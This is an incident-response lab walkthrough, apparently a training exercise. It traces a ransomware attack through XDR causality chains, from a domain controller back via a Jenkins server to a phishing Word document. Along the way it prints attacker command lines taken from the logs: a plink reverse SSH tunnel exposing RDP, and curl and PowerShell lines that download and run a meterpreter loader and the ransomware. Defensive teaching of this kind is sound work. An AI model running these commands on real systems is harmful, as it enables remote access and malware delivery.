# Incident Response
You are enjoying a warm cup of tea on Tuesday evening when you are alerted by one of the System Administrators around 18:30 that the domain controller appears to have been hit by Ransomware. They tell you that they cannot open any of their files and that a note was left on their desktop instructing them to pay a ransom before all of their data will be released on the dark web and lost forever. To make matters worse, after the administrator got back to his desk to log back in, he found that his password no longer worked!

You've been asked to figure out how all this happened so you can fix the security holes in the network. Thankfully, because you have a consolidated logging solution including firewall and endpoint logs, you should have sufficient data to be able to determine the root cause. 

Before we get started it's super important to have familiarity with your infrastructure when threat hunting so we can understand where each of the alerts is coming from and do our best to recognize if assets are behaving abnormally:

![image](https://github.com/TechRinger/SecurED/assets/26468606/01613a63-1c11-44be-9685-59ccef1f1a61)

Log in to your XDR dashboard and start the hunt!

At first glance, we notice that there are several incidents in the dashboard, but one stands out with a maximum score of 100, severity of "High" and at least four hosts that have contributed via alerts to the overall incident:
![image](https://github.com/TechRinger/SecurED/blob/1c3d16c15271c666fae934ba7693728c8a85d1b8/docs/images/Dashboard.png)

When we click on the Incident with the highest score, we are taken to the Incident dashboard that will show us various things such as the number of alerts that have contributed to this incident, the alert source and the assets involved as well as where each incident falls within the MITRE ATT&CK framework:
<img src='https://github.com/TechRinger/SecurED/blob/6302fc448d04ab999d6a93388679f9c4446c3816/docs/images/impact.png'/>
While there are many ways to go about threat hunting, given our scenario where we have details about the symptoms because the administrator told us they were hit with ransomware, probably the best place to star would be by clicking on the "impact" hyperlink in the MITRE ATT&CK framework. The "impact" tactic in the framework is the one that includes "data encrypted for impact" which is most likely where we will see alerts associated with the incident. After clicking on the "impact" link from the above screenshot we are taken to the alerts associated with those MITRE tactics:
<img src='https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-14%20at%2011.30.57%20AM.png'/>

Because the incident was first reported to us by a systems administrator who claims the DC got hit with ransomware, our best bet is to right click on a cell with the name of the domain controller in it and select "Show rows with..." as seen above to filter out extra noise. Because we know the approximate time stamp of the alert, we might want to start searching from Jun 13th and after. Starting with the first alert on the 13th we notice that the category is "malware" and that the source user is a Domain User account rather than the DC Admin account. To further investigate, right click on that alert and select "Investigate Causality Chain>Open Card in new tab":
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-14%20at%2011.36.40%20AM.png'/>

**NOTE** - Alternatively we could have searched for something related to "ransomware" in the "Alert Sources>XDR Agent" dropdown, or clicked on the impact hyperlink in the MITRE ATT&CK TTPmatrix which is where the Data Encryption  technique falls to take us to the same place as the image above did:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-15%20at%203.24.19%20PM.png'/>

We can see a nice graph of undeniably related events in the causality chain view. In order to determine what process was associated with encrypting files we may generally want to start looking at processes from right to left as each process/alert has a parent that initiated it and understanding the logic flow is key to identifying loopholes:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-14%20at%2011.40.11%20AM.png'/>

Following this rationale let's click on the rightmost alert "2E2D.tmp" to see what its contributors are:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-14%20at%2011.50.30%20AM.png'/>

We select the alert tab in the menu as indicated above to narrow down our results. We notice something that clearly demonstrates causality; The LB3.exe executable is responsible for running this process and was executed by user "WHITEHATFUN\jenkins". We also notice that in the File section, it looks like this process seems to be renaming things on behalf of the application "LB3.exe":
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-14%20at%2011.57.52%20AM.png'/>

We need some more data to make an accurate assertion as to the root cause however, so let's move to the left of the causality chain and see if the LB3.exe executable is our problem child. Left click on the LB3.exe alert and you can quickly see that there have been upwards of 30k alerts associated with the "file" category....definitely unusual. Clicking on the "File" category we have our suspicions confirmed...this is ransomware running through various directories and renaming files:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-14%20at%2011.48.13%20AM.png'/>

While this doesn't help us get out of our ransomware situation, it gives us something to focus on....HOW did it get there? If we click on the "Alert" tab we can see that the first alert informs us that this executable was run via "cmd.exe":
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.38.52%20AM.png'/>

Continuing towards the left in the causality chain, let's see what data we can get from the cmd.exe alert. Click on the cmd.exe bubble in the causality chain and in the table below select the "Process" tab to view the cmd.exe child processes :
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.42.39%20AM.png'/>

Above, we can clearly see that cmd.exe ran a powershell command to both downloads the LB3.exe file from the 172.16.160.100 host as well as run it which is why we also see "powershell.exe" in the causality chain as a forked off process that played some role in this attack. The question now is: who or what executed cmd.exe? 

Going back to the causality chain, we see that whoami.exe seems to be responsible for the cmd.exe process, let's confirm this by clicking on the "whoami.exe" bubble:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2012.38.55%20PM.png'/>

Indeed it does look like whoami.exe execuatable is malware which is something Cortex helps us identify simply by noting that any "bubble" encircled with red is identified as malware. We can also see that the path for this malware is NOT the default location for the whoami utility by looking at the "CMD" value above. Clicking on the "process" tab also confirms that this executable spawned the cmd.exe sub process.

Also, what's up with this Jenkins user? This is a name we need to make note of because it's been in all the logs and we know this user is tied to our CI/CD tool located on another windows server in our segmented "DC" zone.


Since we've reached the beginning of the causality chain with no clear indication as to how the file executable was delivered, we must think a little outside the box. Doing some research, we find that the process responsible for the first alert in this causality chain is Windows Management Provisional Host or "wsmprovhost". This application is the hosting process for the WinRM service which in turn is responsible for facilitating powershell remoting...definitely curious as we noticed that powershell has already been used in this attack. While there is no clear indication as to who initiated this attack, all signs seem to point to the user "Jenkins, " the admin user of our CI/CD pipeline tool in the data center named "Jenkins". Let's see if we can spot any funny business on that server around the same time.

Returning back to the main incident, let's filter out some noise by selecting "Agent Sources" and then "XDR Agent". When we are taken to the Incident Alerts Table we can right-click on an entry caused by our Jenkins server "WIN-E7MVNT898UV" and select "Show rows with ...":
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.04.02%20PM.png'/>

<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.06.38%20PM.png'/>

Remember that we are looking for incidents on the day the attack was reported to us which was the 13th of June, so take care to scroll down to that day. When the results are filtered out, we obviously want to focus on anything with a "High" severity. Also, since we know that the causality chain for the incident on the domain controller started on June 13th, let's focus on alerts that day. Looking through the descriptions we can quickly spot a most unfortunate alert that almost always is attributable to malicious behavior "Meterpreter_86[was matched]":
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.08.55%20PM.png'/>

Let's see what we can find out by digging into the causality chain that this alert is part of by right clicking on the alert and selecting "Investigate Causality Chain". When the causality chain pops up we immediately notice where cortex has detected malware in the COMSurrogate.exe executable. Let's expand the COMSurrogate.exe bubble to see the subprocesses it spawned by right clicking on it and selecting "View children". We see that it was responsible for starting the cmd.exe process so lets keep building out the "bubles" to view their children until we get either to the end or to something interesting:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.21.36%20PM.png'/>

After some poking around we find powershell...definitely normal behavior, but given the context with which it was invoked and the timeline around it, this is something we need to look into. Looking down at the alerts we see that powershell was responsible for creating an "Outgoing" network connection to our data center! In the alert description, we also see that the destination port was 5985 which is used for WinRM which also uses wsmprovhost to handle connection requests. Could be a coincidence but we are all in IT and we don't believe in coincidence right?
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%209.48.22%20PM.png'/> 

To confirm our suspicions, let's compare the timestamps from the Jenkins box (who's user was responsible for the alerts on the DC) and the first alert we received from the DC tied to the wsmprovhost process.

## Jenkins:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.40.20%20PM.png'/>

## DC:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.34.56%20PM.png'/>

They match! We knew our intuition wouldn't let us down. There is still an issue that I see that bothers me slightly....why are the malicious executables different? They seem to have the same behavior but this might cause our investigation to take a little longer. On a hunch, I decide to open up both causality chains to look at the file hash of both executables and can confirm that they are indeed the same file so we know we are definitely on the right track:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-20%20at%2010.49.43%20PM.png'/>

Let's pause for a moment and recognize that the process responsible for the Jenkins causality chain was jenkins.exe. It would behoove us to have a conversation with the server admin responsible for this service to find out what it does and how it works to aid our hunting. After speaking with them they told us what its role is and that it has the ability to run commands. When we drill down into each of the bubbles we see that the cmd.exe process that spawned the COMSurrogate executable did so via a batch file which the admin mentioned was one of its features. It seems like someone likely got access to the Jenkins box and possibly found out how to execute commands on it from the web interface (Java.exe correlation) to download and run the file. We see in the cmd.exe bubble that there was a batch script associated with the COMSurrogate.exe file so we ask the web admin if there is a way to see old jobs/tasks on Jenkins to confirm this utility is what caused the executable to run and this is what they sent us:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-21%20at%2010.38.22%20AM.png'/>

<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-21%20at%2010.41.24%20AM.png'/>

We've now confirmed that the Jenkins webapp was the conduit the attacker leveraged to execute local system commands. How did they do this though? A software user probably should have rights beyond the scope of what the application can do. We find that in a previous build the attacker looked at the rights associated with this service before running further commands and discovered that this user has full domain admin privileges:
<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-21%20at%2010.45.49%20AM.png'/>

This is certainly something that needs to be addressed by adhering to the core tenants of zero trust! While we can see that the file was executed, we want to see if we can find out how the file got on the server...after all, there is no access to the DC from the public internet and very strict controls using app-id to only allow the DC zone boxes to access certain things on the public internet with a threat prevention profile tied to the policy, so unless this was an ssl session and we weren't decrypting, this file likely was grabbed from an internal resource. Since the Java executable is responsible for spawning the cmd process and we don't see any file transfers in the cmd.exe "bubbles", let's move left in the causality chain to the 

<img src = 'https://github.com/TechRinger/SecurED/blob/27af9a845707cdb5f1602d8193eb334e76cb0ace/docs/images/Screenshot%202023-06-21%20at%2010.56.55%20AM.png'/>
This would be a good time to log into the web server and remove that file from the web root directory! How did the user get into Jenkins though? When we look closer at the log above we can see that the user who initiated the build was "administrator". This might be confusing because the cortex logs show that the user was "WHITEHATFUN\Jenkins" but that is because the account associated with running the batch script is not the individual user, but the service account associated with the application as it needs permissions to run system level scripts. We ask the admin what the authentication method is to get into the server and he embarrassingly tells us that the login account is still the default while they work through limiting access to specific admin-group users on the domain...what a shame!

Since we've again reached the beginning of this causality chain, its time to do some more digging elsewhere. While there are several ways to approach this situation, let's change tactics to show the power of having multiple log sources colocated in single platform! Because we know that Jenkins is a web service and we know the IP address, we can query the network logs to see what was connecting to the Jenkins server around the time the jenkins.exe process started alerting us in the previous causality chain. Also, we suspect there must have been a pivot point in the network or an angry employee because there is no way to access this server from outside of the network. Go to the query builder by clicking on the orange Incident Response shield. Once there, select the "Network" icon:
<img src = 'https://github.com/TechRinger/SecurED/blob/c78cf7037cf6a1a60e843c57d356dc1f975a1788/docs/images/Screenshot%202023-06-21%20at%204.55.14%20PM.png'>
When we are brought to the query page, let's plug in the information we know will narrow down our search. Set the Remote IP field to be the Jenkins server, the remote port to be the port it serves web content on (8080) and the the to be between the 12th and the 13th of June. Next hit run:
<img src = 'https://github.com/TechRinger/SecurED/blob/c78cf7037cf6a1a60e843c57d356dc1f975a1788/docs/images/Screenshot%202023-06-21%20at%205.01.10%20PM.png'>
Immediately we see some alarming behavior; the logs are filled with connection attempts around the time of the exploit from the domain user "vader" to the Jenkins server. Perhaps more ominous is that we can also see a bunch of logs tied to the nmap application which is (more often than not) used for no good. 
<img src = 'https://github.com/TechRinger/SecurED/blob/c78cf7037cf6a1a60e843c57d356dc1f975a1788/docs/images/Screenshot%202023-06-21%20at%205.09.53%20PM.png'>
We could assume Vader is the root of our pain, but assumptions make a you-know-what out of U and ME. Perhaps Vader is the model employee who also works on automation projects, requiring access to the CI/CD pipeline tools at Whitehatfun!

Turns out Vader could not have been the culprit here because he didn't even know what Jenkins was and claimed to be "On Vacation destroying Jedi starting June 13th" (whatever that means). Lets return to the Incident section of Cortex and in the Alert Sources section click "See all" (Disregard the green line under XDR Agent as this is a copied image):
<img src = 'https://github.com/TechRinger/SecurED/blob/c78cf7037cf6a1a60e843c57d356dc1f975a1788/docs/images/Screenshot%202023-06-14%20at%2011.04.59%20AM.png'>
Because I caused all of this destruction and I don't want to misdirect you let's change the timestamp by clicking the funnel button next to the Timestamp column and changed the timeframe to be "Custom" and have the date set as June 21st for the start time and the end time:
<img src = 'https://github.com/TechRinger/SecurED/blob/9345ab1b9271a7fbaf2ca8b4bce89c9fcb387bff/docs/images/Screenshot%202023-06-22%20at%203.05.55%20PM.png'>
As you are, no doubt, accustomed to doing now, filter in the rows with Vader's computer by right clicking on the computer name next to one of his log entries and selecting "Show rows with":
<img src = 'https://github.com/TechRinger/SecurED/blob/9345ab1b9271a7fbaf2ca8b4bce89c9fcb387bff/docs/images/Screenshot%202023-06-21%20at%205.53.31%20PM.png'>
Again, to avoid confusion lets right click on the PAN NGFW alert with the timestamp (June 21st 2023 21:23:05) on the 12th from Vader's agent and "Investigate Causality Chain". When the causality chain pops up something that may immediately stand out is that there is a new addition to the causality chain; a firewall log correlation! We also see the same pesky, red encircled whoami.exe process...we MUST be on the right track! Let's start on the right side again and see what info we can dig up with regards to that plink.exe process which is a command line interface for putty:
<img src = 'https://github.com/TechRinger/SecurED/blob/9345ab1b9271a7fbaf2ca8b4bce89c9fcb387bff/docs/images/Screenshot%202023-06-22%20at%2012.00.56%20PM.png'>
Right out of the gate we notice a normal putty command that may have sketchy intentions. 

## A quick excerpt on SSH tunneling:
```bash
plink.exe -ssh -R
```
This instructs the local computer to set up an ssh tunnel using the (-R)emote option which instructs the target to configure itself in the manner configured next:
```bash
13389:localhost:3389 -P 22
```
This tells said target to install a rule in its forwarding table to take any traffic destined to itself and forward it on port 3389 through the ssh tunnel to the host that instantiated it
```bash
-l kali -pw password 172.16.160.100
```
This instructs putty to send "kali" as the (L)ogin user and "password" as the (-p[ass]w[ord]) to the host at IP 172.16.160.100.

Being that 3389 is the port RDP uses, it seems that whoever initiated this wanted to open up an RDP session to Vader, but because the destination host is unable to route to Vader's machine and since they had a local connection via a meterpreter reverse shell(presumably, if this is the same executable we've seen on Jenkins and the DC) they had to make a connection outbound to the machine in order to have the machine access Vader of RDP (Clear as mud?).

## Back to threat hunting
Clearly cmd.exe was the process that invoked this and as we know now, "whoami.exe/COMSurrogate" is an executable that spawns a meterpreter reverse shell which is why we always see cmd.exe start after it. What we still don't know is where the malware came from. What is also interesting in this causality chain is that whoami.exe was called out by the cmd.exe process because it seemed to be referenced itself by the Microsoft Word application! One thing to note is that the microsoft word executable is not encircled with red which means it knows the application has a trusted signature on it, so there is a possibility that something within the document it was accessing was likely the root cause. 

Having the firewall logs sent to the same repository as your endpoint logs grants you the added benefit of correlating malicious behavior with features that the firewall can see (URL/DNS/Threat/etc.), both increasing the fidelity of the disparate systems alerts as well as adding context that sometimes wouldn't be recognized by the endpoint solutions alone. In the case of this causality chain, clicking on the firewall icon will confirm what the XDR Agent noted that this document is malware because it spawned a meterpreter session:
<img src = 'https://github.com/TechRinger/SecurED/blob/9345ab1b9271a7fbaf2ca8b4bce89c9fcb387bff/docs/images/Screenshot%202023-06-22%20at%2012.33.51%20PM.png'>
Lets focus on the "WINWORD.EXE" process now to see if we can determine what word document caused this cmd prompt to download and execute the whoami.exe file:
<img src = 'https://github.com/TechRinger/SecurED/blob/9345ab1b9271a7fbaf2ca8b4bce89c9fcb387bff/docs/images/Screenshot%202023-06-22%20at%2012.38.02%20PM.png'>
It looks like the word process spawned a few commands with some very useful information in them:

	curl -o ... http://172.168.160.10/whoami.exe
	c:\Users\Publice\whoami.exe

The most notable thing is that, yet again, we see our public webserver referenced as the location to grab the malware we've seen many times up to this point. But why was this function done via word this time? Things we can infer:

	a) We know that almost all of the malicious files thus far (save for LB3.exe) have been grabbed directly from the web server
	b) The web server is the only publicly available asset thanks to DNAT (or FQDN with pubilc IP)
	c) None of the other infected boxes are workstations, which is likely why we don't see WINWORD.exe giving us headaches.

What this tells me is that there was likely a vulnerability on the web server that needs to get patched up, and that if it was exploited and is used as a file server for the whoami.exe malware rather than just placing it directly on the user machines and servers that the attacker was unable to branch out of the DMZ zone. The next course of action they took after staging the reverse shell executable was to try to reach out to users likely via a phishing campaign, enticing them to grab the file and run it to give him access to domain computers.

Let's see if we can corroborate. Right click on the "chrome.exe" bubble and select "View children" to see why it was included in the causality chain and hopefully we can identify why WINWORD.exe was referenced:
<img src = 'https://github.com/TechRinger/SecurED/blob/1e5d67dac9c56d37e0116944df97d531d79b2268/docs/images/Screenshot%202023-06-22%20at%201.00.24%20PM.png'>
When you scroll to the bottom we finally see a call to the Word subprocess and we can see that it was referenced because Vader decided to click on a compelling link:
<img src = 'https://github.com/TechRinger/SecurED/blob/1e5d67dac9c56d37e0116944df97d531d79b2268/docs/images/Screenshot%202023-06-22%20at%201.02.42%20PM.png'>

Let's see if we can find out what the document is doing using our XDR tool. Exit out of the child processes and in the table below, click the "process" submenu. Scroll to the right until you get to the TARGET_PROCESS_COMMAND column and look for a cell that has cmd.exe in it:

![image](https://github.com/TechRinger/SecurED/assets/26468606/3cbbda86-b059-4dcc-b3b2-3e1d2f707a33)


This is clearly how our attacker got in! This document was responsible for the cmd.exe process calls we saw above, utilizing curl to grab the whoami.exe file from the web server. We can confirm this by grabbing the file and inspecting it:
<img src = 'https://github.com/TechRinger/SecurED/blob/509668f39b0732c69ee8417670c2191f66d787dd/docs/images/Screenshot%202023-06-22%20at%202.15.39%20PM.png'>
We should probably run a scan against this file hash against all of our endpoints, remove it and quarantine the endpoints for further analysis...That will at least stop the bleeding temporarily. 

What it won't stop is preventing other users from accidentally happening about the whoami.exe file on the web server OR other files from being uploaded to the web server. We need to have the server admin identify how files can be uploaded to the web server and lock it down.